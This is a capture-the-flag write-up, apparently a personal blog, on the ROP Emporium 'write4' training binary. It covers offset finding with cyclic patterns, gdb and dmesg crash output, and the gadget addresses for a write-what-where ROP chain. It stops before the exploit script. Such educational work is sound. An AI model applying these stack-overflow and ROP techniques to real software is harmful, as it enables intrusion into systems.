# write4

As usual the [challenge description](https://ropemporium.com/challenge/write4.html)
gives us a clear target for our ROP chain. We need to call `print_file@plt` with
the file path "flag.txt" as its first argument. It might not be a coincidence
that the path is exactly 8 bytes, the same size as a pointer.

Another crucial hint is to look for a gadget that will let us write to memory,
i.e.  `mov [reg], reg`.

## Information Gathering

### Protections

The `checksec` utility verified that NX is enabled as expected.

```sh
$ checksec write4
[*] '/home/------/rop_emporium_all_challenges/04_write4/write4'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    RUNPATH:    b'.'
    Stripped:   No
```

### Offset to Return Address

I expected offset verification with `pwn cyclic` to go smoothly this time
around, but it did not. With an expected offset of 40, 70 characters is ample.
Moreover, I remembered to set the `-n` flag for a 64-bit executable.

```sh
$ pwn cyclic 70 -n 8
aaaaaaaabaaaaaaacaaaaaaadaaaaaaaeaaaaaaafaaaaaaagaaaaaaahaaaaaaaiaaaaa
```

I ran the executable through `gdb` and overwrote the return address for a crash.

```sh
$ gdb -q ./write4
Reading symbols from ./write4...

This GDB supports auto-downloading debuginfo from the following URLs:
  <https://debuginfod.elfutils.org>
Enable debuginfod for this session? (y or [n]) n
Debuginfod has been disabled.
To make this setting permanent, add 'set debuginfod enabled off' to .gdbinit.
(No debugging symbols found in ./write4)
(gdb) r
Starting program: /home/------/rop_emporium_all_challenges/04_write4/write4
[Thread debugging using libthread_db enabled]
Using host libthread_db library "/nix/store/754mnxiiif3q5jm5qvczm0a0d50bp9zf-glibc-2.44-57/lib/libthread_db.so.1".
write4 by ROP Emporium
x86_64

Go ahead and give me the input already!

> aaaaaaaabaaaaaaacaaaaaaadaaaaaaaeaaaaaaafaaaaaaagaaaaaaahaaaaaaaiaaaaa
Thank you!

Program received signal SIGSEGV, Segmentation fault.
0x00007ffff7c00942 in pwnme () from ./libwrite4.so
(gdb) bt
#0  0x00007ffff7c00942 in pwnme () from ./libwrite4.so
#1  0x6161616161616166 in ?? ()
#2  0x6161616161616167 in ?? ()
#3  0x6161616161616168 in ?? ()
#4  0x000a616161616169 in ?? ()
#5  0x00007fffffffb6a8 in ?? ()
#6  0x00000001f7fc0000 in ?? ()
#7  0x0000000000400607 in frame_dummy ()
Backtrace stopped: Cannot access memory at address 0x616161616161616d
(gdb) exit
A debugging session is active.

	Inferior 1 [process 4282] will be killed.

Quit anyway? (y or n) y
```

The crazy thing is that not only was the offset not 40, it wasn't even a
possible value. If we cross-reference the address with an ASCII table, the
address is "aaaaaaam" and those are not bytes that were emitted by our sequence
of 70 bytes.

```sh
$ pwn cyclic -l 0x616161616161616d -n 8
96
```

It's likely I made a mistake in ignorance, so let's try the `dmesg` approach and
assume the offset really is the expected value of 40.

First it was necessary to open a new terminal (outside of the Nix environment),
so that `sudo` would be available.

```sh
$ sudo dmesg -C
[sudo] password for ------:
```

Then I fed the vulnerable program 40 bytes of "A...B...C...D..." followed by
"XXXXX" to potentially overwrite the low-order 5 bytes of the return address,
leaving the high-order 3 bytes of the original canonical address intact.

```sh
$ ./write4
write4 by ROP Emporium
x86_64

Go ahead and give me the input already!

> AAAAAAAAAABBBBBBBBBBCCCCCCCCCCDDDDDDDDDDXXXXX
Thank you!
Segmentation fault (core dumped)
$ sudo dmesg -t
show_signal_msg: 4 callbacks suppressed
write4[5581]: segfault at a5858585858 ip 00000a5858585858 sp 00007ffe7a180830 error 14 in libc.so.6[7e4ceb600000+28000] likely on CPU 0 (core 0, socket 0)
Code: Unable to access opcode bytes at 0xa585858582e.
```

We did get the expected segfault, not a general protection fault. The
instruction pointer was overwritten with exactly five "X" `0x58` bytes; however,
I don't understand the message "Unable to access opcode bytes at 0xa585858582e."
because the final byte in that sequence, `0x2e` corresponds to a period, which
is not a byte in our malicious input.

In short, we have verified the expected 40 byte offset is correct, but raised
some red flags along the way.

### Gadgets

The command `objdump -d write4 | less` and a little scrolling led to some
useful information.

```sh
0000000000400617 <usefulFunction>:
  400617:       55                      push   %rbp
  400618:       48 89 e5                mov    %rsp,%rbp
  40061b:       bf b4 06 40 00          mov    $0x4006b4,%edi
  400620:       e8 eb fe ff ff          call   400510 <print_file@plt>
  400625:       90                      nop
  400626:       5d                      pop    %rbp
  400627:       c3                      ret

0000000000400628 <usefulGadgets>:
  400628:       4d 89 3e                mov    %r15,(%r14)
  40062b:       c3                      ret
  40062c:       0f 1f 40 00             nopl   0x0(%rax)
```

1. The address `0x400620` will call `print_file@plt` for us.

2. The gadget at `0x400628` has the form `mov [reg], reg` we were told to look
for, if we bear in mind the differences between Intel and AT&T syntax.

To weaponize the gadget above, it would help to first pop our file path into
`r14` and later move `r15` into `rdi` before calling `print_file()`.

```sh
$ ropper -f write4 --search pop
[INFO] Load gadgets for section: LOAD
[LOAD] loading... 100%
[LOAD] removing double gadgets... 100%
[INFO] Searching for gadgets: pop

[INFO] File: write4
0x000000000040068c: pop r12; pop r13; pop r14; pop r15; ret;
0x000000000040068e: pop r13; pop r14; pop r15; ret;
0x0000000000400690: pop r14; pop r15; ret;
0x0000000000400692: pop r15; ret;
0x000000000040057b: pop rbp; mov edi, 0x601038; jmp rax;
0x000000000040057b: pop rbp; mov edi, 0x601038; jmp rax; nop dword ptr [rax + rax]; pop rbp; ret;
0x00000000004005bd: pop rbp; mov edi, 0x601038; jmp rax; nop dword ptr [rax]; pop rbp; ret;
0x000000000040068b: pop rbp; pop r12; pop r13; pop r14; pop r15; ret;
0x000000000040068f: pop rbp; pop r14; pop r15; ret;
0x0000000000400588: pop rbp; ret;
0x0000000000400693: pop rdi; ret;
0x0000000000400691: pop rsi; pop r15; ret;
0x000000000040068d: pop rsp; pop r13; pop r14; pop r15; ret;
```

## Robust Scripting

The previous scripts were quick-and-dirty. This time I'm applying best
practices. Star imports like `from pwn import *` are anathema because they
pollute the namespace, but PwnTools exploits nearly always start with that. This
time I will use `pylint` for linting and `mypy` for type checking as if this
were a robust script for use at work.

It may be a waste of time, but the experiment seems worthwhile.
